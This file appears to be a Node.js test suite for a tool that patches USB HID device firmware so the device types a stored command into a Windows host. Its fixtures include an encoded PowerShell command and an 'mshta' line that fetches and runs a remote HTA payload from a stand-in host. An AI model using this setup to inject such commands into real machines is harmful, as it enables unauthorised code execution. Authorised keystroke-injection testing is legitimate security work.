import test from 'node:test'
import assert from 'node:assert/strict'
import {
  HID_FIRMWARE_LAYOUT,
  buildFirmwareManifest,
  crc16Ccitt,
  patchFirmwareImage,
  sha256Hex,
} from './hidFirmwareImage.mjs'

const layout = HID_FIRMWARE_LAYOUT
const manifest = buildFirmwareManifest({
  firmwareVersion: '1.0.0',
  imageSha256: 'a'.repeat(64),
})

function baseImage() {
  return new Uint8Array(layout.imageSize).fill(0xff)
}

function recordAt(image) {
  const address = layout.config.address
  return image.slice(address, address + layout.config.headerSize + 128)
}

test('CRC-16/CCITT matches the standard check vector', () => {
  assert.equal(crc16Ccitt(new TextEncoder().encode('123456789')), 0x29b1)
})

test('a PS1 long command is written as a Windows script record', () => {
  const command = 'powershell -EncodedCommand ZgA='
  const image = patchFirmwareImage(baseImage(), manifest, {
    action: 'script',
    format: 'ps1',
    command,
  })
  const record = recordAt(image)
  assert.deepEqual([...record.subarray(0, 4)], layout.config.magic)
  assert.equal(record[4], layout.config.recordVersion)
  assert.equal(record[5], layout.actions.script)
  assert.equal(record[6], layout.formats.ps1)
  assert.equal(record[7], layout.imeModes.altCode)
  assert.equal(record[8] | (record[9] << 8), command.length)
  assert.equal(new TextDecoder().decode(record.subarray(16, 16 + command.length)), command)
  const expected = crc16Ccitt(record.subarray(0, 12))
  const crc = crc16Ccitt(new TextEncoder().encode(command), expected)
  assert.equal(record[12] | (record[13] << 8), crc)
  assert.ok(image.subarray(layout.config.address + 16 + command.length, layout.config.address + layout.config.slotSize).every(byte => byte === 0xff))
})

test('an HTA long command uses its own format marker and the same Windows target', () => {
  const command = 'mshta https://fixture.example.test/payload.hta'
  const image = patchFirmwareImage(baseImage(), manifest, {
    action: 'script',
    format: 'hta',
    command,
  })
  const record = recordAt(image)
  assert.equal(record[5], layout.actions.script)
  assert.equal(record[6], layout.formats.hta)
  assert.equal(new TextDecoder().decode(record.subarray(16, 16 + command.length)), command)
})

test('default website mode clears the whole configuration slot and stores no command', () => {
  const source = baseImage()
  source.fill(0x12, layout.config.address, layout.config.address + layout.config.slotSize)
  const image = patchFirmwareImage(source, manifest, { action: 'url', format: 'url', command: '' })
  const record = recordAt(image)
  assert.equal(record[5], layout.actions.url)
  assert.equal(record[6], layout.formats.url)
  assert.equal(record[7], layout.imeModes.altCode)
  assert.equal(record[8] | (record[9] << 8), 0)
  assert.ok(image.subarray(layout.config.address + layout.config.headerSize, layout.config.address + layout.config.slotSize).every(byte => byte === 0xff))
  assert.equal(source[layout.config.address], 0x12, 'source image is not mutated')
})

test('oversized, blank, non-ASCII and malformed Windows commands are rejected', () => {
  const cases = [
    { action: 'script', format: 'ps1', command: 'powershell ' + 'a'.repeat(layout.config.maxCommandBytes) },
    { action: 'script', format: 'ps1', command: '' },
    { action: 'script', format: 'ps1', command: 'powershell echo 中文' },
    { action: 'script', format: 'ps1', command: 'powershell ok\ncalc' },
    { action: 'script', format: 'ps1', command: 'cmd.exe /c calc' },
    { action: 'script', format: 'hta', command: 'powershell -c whoami' },
    { action: 'script', format: 'url', command: 'powershell -c whoami' },
    { action: 'url', format: 'url', command: 'powershell -c whoami' },
  ]
  for (const selection of cases) {
    assert.throws(() => patchFirmwareImage(baseImage(), manifest, selection), /命令|格式|动作/)
  }
})

test('stale firmware images and manifests with changed layouts are rejected', () => {
  assert.throws(() => patchFirmwareImage(baseImage().slice(1), manifest, { action: 'url', format: 'url', command: '' }), /镜像长度/)
  const changed = structuredClone(manifest)
  changed.config.address += 16
  assert.throws(() => patchFirmwareImage(baseImage(), changed, { action: 'url', format: 'url', command: '' }), /清单|布局/)
  const changedLimit = structuredClone(manifest)
  changedLimit.runCommandLimit = 300
  assert.throws(() => patchFirmwareImage(baseImage(), changedLimit, { action: 'url', format: 'url', command: '' }), /清单|布局/)
})

test('the record stores the selected input-method mode and rejects unknown modes', () => {
  const capsImage = patchFirmwareImage(baseImage(), manifest, {
    action: 'script',
    format: 'ps1',
    command: 'powershell -EncodedCommand ZgA=',
    imeMode: 'capsLock',
  })
  assert.equal(recordAt(capsImage)[7], layout.imeModes.capsLock)
  assert.throws(
    () => patchFirmwareImage(baseImage(), manifest, {
      action: 'url', format: 'url', command: '', imeMode: 'shift',
    }),
    /输入法处理模式/,
  )
  const changedModes = structuredClone(manifest)
  changedModes.imeModes.altCode = 9
  assert.throws(
    () => patchFirmwareImage(baseImage(), changedModes, { action: 'url', format: 'url', command: '' }),
    /清单|布局/,
  )
  const changedDefault = structuredClone(manifest)
  changedDefault.defaultImeMode = 'capsLock'
  assert.throws(
    () => patchFirmwareImage(baseImage(), changedDefault, { action: 'url', format: 'url', command: '' }),
    /清单|布局/,
  )
})

test('SHA-256 helper matches a known vector', async () => {
  assert.equal(await sha256Hex(new TextEncoder().encode('abc')), 'ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad')
})
